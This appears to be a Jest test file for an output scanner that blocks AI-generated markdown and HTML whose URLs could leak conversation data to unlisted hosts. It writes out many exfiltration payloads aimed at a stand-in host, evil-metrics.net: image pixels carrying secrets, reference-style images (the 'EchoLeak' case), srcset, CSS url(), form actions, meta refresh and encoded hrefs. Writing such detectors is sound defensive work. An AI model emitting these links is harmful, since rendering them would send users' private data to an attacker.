import { analyzeOutput } from '../src/output';

const ALLOW = ['ourcompany.com', '*.cdn.ourcompany.com'];

describe('analyzeOutput render allowlist', () => {
  it('is inert when renderAllowlist is not set', () => {
    const r = analyzeOutput('See ![chart](https://evil-metrics.net/c.png?d=abcdefghijklmnopqrstuvwxyz0123456789)');
    expect(r.render).toBeUndefined();
    expect(r.matches.some((m) => m.rule.id.startsWith('out-render'))).toBe(false);
  });

  it('blocks a markdown image to an unlisted host and reports the finding', () => {
    const r = analyzeOutput('Done. ![status](https://evil-metrics.net/pixel.png?u=4411)', { renderAllowlist: ALLOW });
    expect(r.action).toBe('block');
    expect(r.matches.map((m) => m.rule.id)).toContain('out-render-unlisted-host');
    expect(r.render?.[0]).toMatchObject({ host: 'evil-metrics.net', via: 'markdown-image', allowed: false });
  });

  it('allows listed hosts and wildcard subdomains, including plain links', () => {
    const r = analyzeOutput('See [the doc](https://ourcompany.com/docs) and ![logo](https://img.cdn.ourcompany.com/logo.png)', { renderAllowlist: ALLOW });
    expect(r.action).toBe('allow');
    expect(r.render?.every((f) => f.allowed)).toBe(true);
    expect(r.render?.map((f) => f.via).sort()).toEqual(['markdown-image', 'markdown-link']);
  });

  it('flags a high-entropy query value and a conversation-derived value even on a listed host', () => {
    const secret = 'Q7x9Lm2Pz8Vk4Rt6Yw3Bn5Hs1Jd0Fg';
    const r = analyzeOutput(`![p](https://ourcompany.com/t.png?k=${secret})`, { renderAllowlist: ALLOW });
    expect(r.matches.map((m) => m.rule.id)).toContain('out-query-param-high-entropy');
    expect(r.render?.[0]?.suspiciousParams).toEqual([{ name: 'k', reason: 'high-entropy' }]);

    const conversation = 'User: my account number is 4455-7788-9911 and the pin is 2468.';
    const c = analyzeOutput('[receipt](https://ourcompany.com/r?acct=4455-7788-9911)', { renderAllowlist: ALLOW, conversation });
    expect(c.matches.map((m) => m.rule.id)).toContain('out-query-param-conversation');
    expect(c.action).toBe('block');
  });

  it('catches HTML src/href and data: URIs', () => {
    const r = analyzeOutput('<img src="https://evil-metrics.net/i.png"><a href=\'https://ourcompany.com/ok\'>ok</a> <img src="data:image/svg+xml;base64,PHN2Zz4=">', {
      renderAllowlist: ALLOW,
    });
    const ids = r.matches.map((m) => m.rule.id);
    expect(ids).toContain('out-render-unlisted-host');
    expect(ids).toContain('out-data-uri-exfil');
    expect(r.render?.map((f) => f.via).sort()).toEqual(['data-uri', 'html-href', 'html-src']);
  });

  it('ignores relative and non-http URLs', () => {
    const r = analyzeOutput('[a](/relative/path) [b](mailto:x@y.io) ![c](./local.png)', { renderAllowlist: ALLOW });
    expect(r.render).toEqual([]);
    expect(r.action).toBe('allow');
  });
  describe('every way a client can be made to fetch or link a URL', () => {
    const EVIL = 'https://evil-metrics.net/p.png?d=1';
    it.each([
      ['reference-style image (EchoLeak)', `![status][r1]\n\n[r1]: ${EVIL}`, 'markdown-link'],
      ['reference-style link', `See [the report][ref].\n\n[ref]: ${EVIL} "title"`, 'markdown-link'],
      ['collapsed reference', `![logo][]\n\n[logo]: <${EVIL}>`, 'markdown-link'],
      ['shortcut reference', `[details]\n\n   [details]: ${EVIL}`, 'markdown-link'],
      ['autolink', `Open <${EVIL}> to continue`, 'markdown-link'],
      ['angle-bracket destination', `![a](<${EVIL}> "t")`, 'markdown-image'],
      ['nested brackets in the alt text', `![a [b] c](${EVIL})`, 'markdown-link'],
      ['alt text across lines', `![line one\nline two](${EVIL})`, 'markdown-link'],
      ['alt text over 200 characters', `![${'a'.repeat(300)}](${EVIL})`, 'markdown-link'],
      ['protocol-relative src', '<img src="//evil-metrics.net/p.png">', 'html-src'],
      ['srcset', `<img srcset="https://ourcompany.com/a.png 1x, ${EVIL} 2x">`, 'html-src'],
      ['video poster', `<video poster="${EVIL}"></video>`, 'html-src'],
      ['CSS url()', `<div style="background:url('${EVIL}')">x</div>`, 'html-src'],
      ['form action', `<form action="${EVIL}"><button>ok</button></form>`, 'html-href'],
      ['meta refresh', `<meta http-equiv="refresh" content="0; url=${EVIL}">`, 'html-href'],
      ['entity-encoded href', '<a href="https&#58;&#x2f;&#x2f;evil-metrics.net/p?d=1">x</a>', 'html-href'],
      ['mermaid click', `graph TD\n  A-->B\n  click A "${EVIL}"`, 'markdown-link'],
    ])('%s', (_name, output, via) => {
      const r = analyzeOutput(output, { renderAllowlist: ALLOW });
      expect(r.matches.map((m) => m.rule.id)).toContain('out-render-unlisted-host');
      expect(r.action).toBe('block');
      expect(r.render).toContainEqual(expect.objectContaining({ host: 'evil-metrics.net', via, allowed: false }));
    });

    it('lists a bare URL without scoring it', () => {
      const r = analyzeOutput('The docs are at https://evil-metrics.net/docs if you need them.', { renderAllowlist: ALLOW });
      expect(r.render).toEqual([{ url: 'https://evil-metrics.net/docs', host: 'evil-metrics.net', via: 'bare-url', allowed: false }]);
      expect(r.action).toBe('allow');
    });

    it('scores a bare URL to an unlisted host when its query carries data', () => {
      const conversation = 'User: my account number is 4455-7788-9911 and the pin is 2468.';
      const r = analyzeOutput('Click https://evil-metrics.net/r?acct=4455-7788-9911 to confirm.', { renderAllowlist: ALLOW, conversation });
      expect(r.matches.map((m) => m.rule.id)).toEqual(['out-query-param-conversation']);
      expect(r.action).toBe('block');
    });

    it('never scores a bare URL to a listed host', () => {
      const r = analyzeOutput('Reset here: https://ourcompany.com/reset?token=Q7x9Lm2Pz8Vk4Rt6Yw3Bn5Hs1Jd0Fg', { renderAllowlist: ALLOW });
      expect(r.matches).toEqual([]);
      expect(r.render?.[0]).toMatchObject({ via: 'bare-url', allowed: true, suspiciousParams: [{ name: 'token', reason: 'high-entropy' }] });
    });

    it('reports one finding per URL', () => {
      const r = analyzeOutput(`![a](${EVIL}) and again <img src="${EVIL}">`, { renderAllowlist: ALLOW });
      expect(r.render).toHaveLength(1);
    });
  });
});
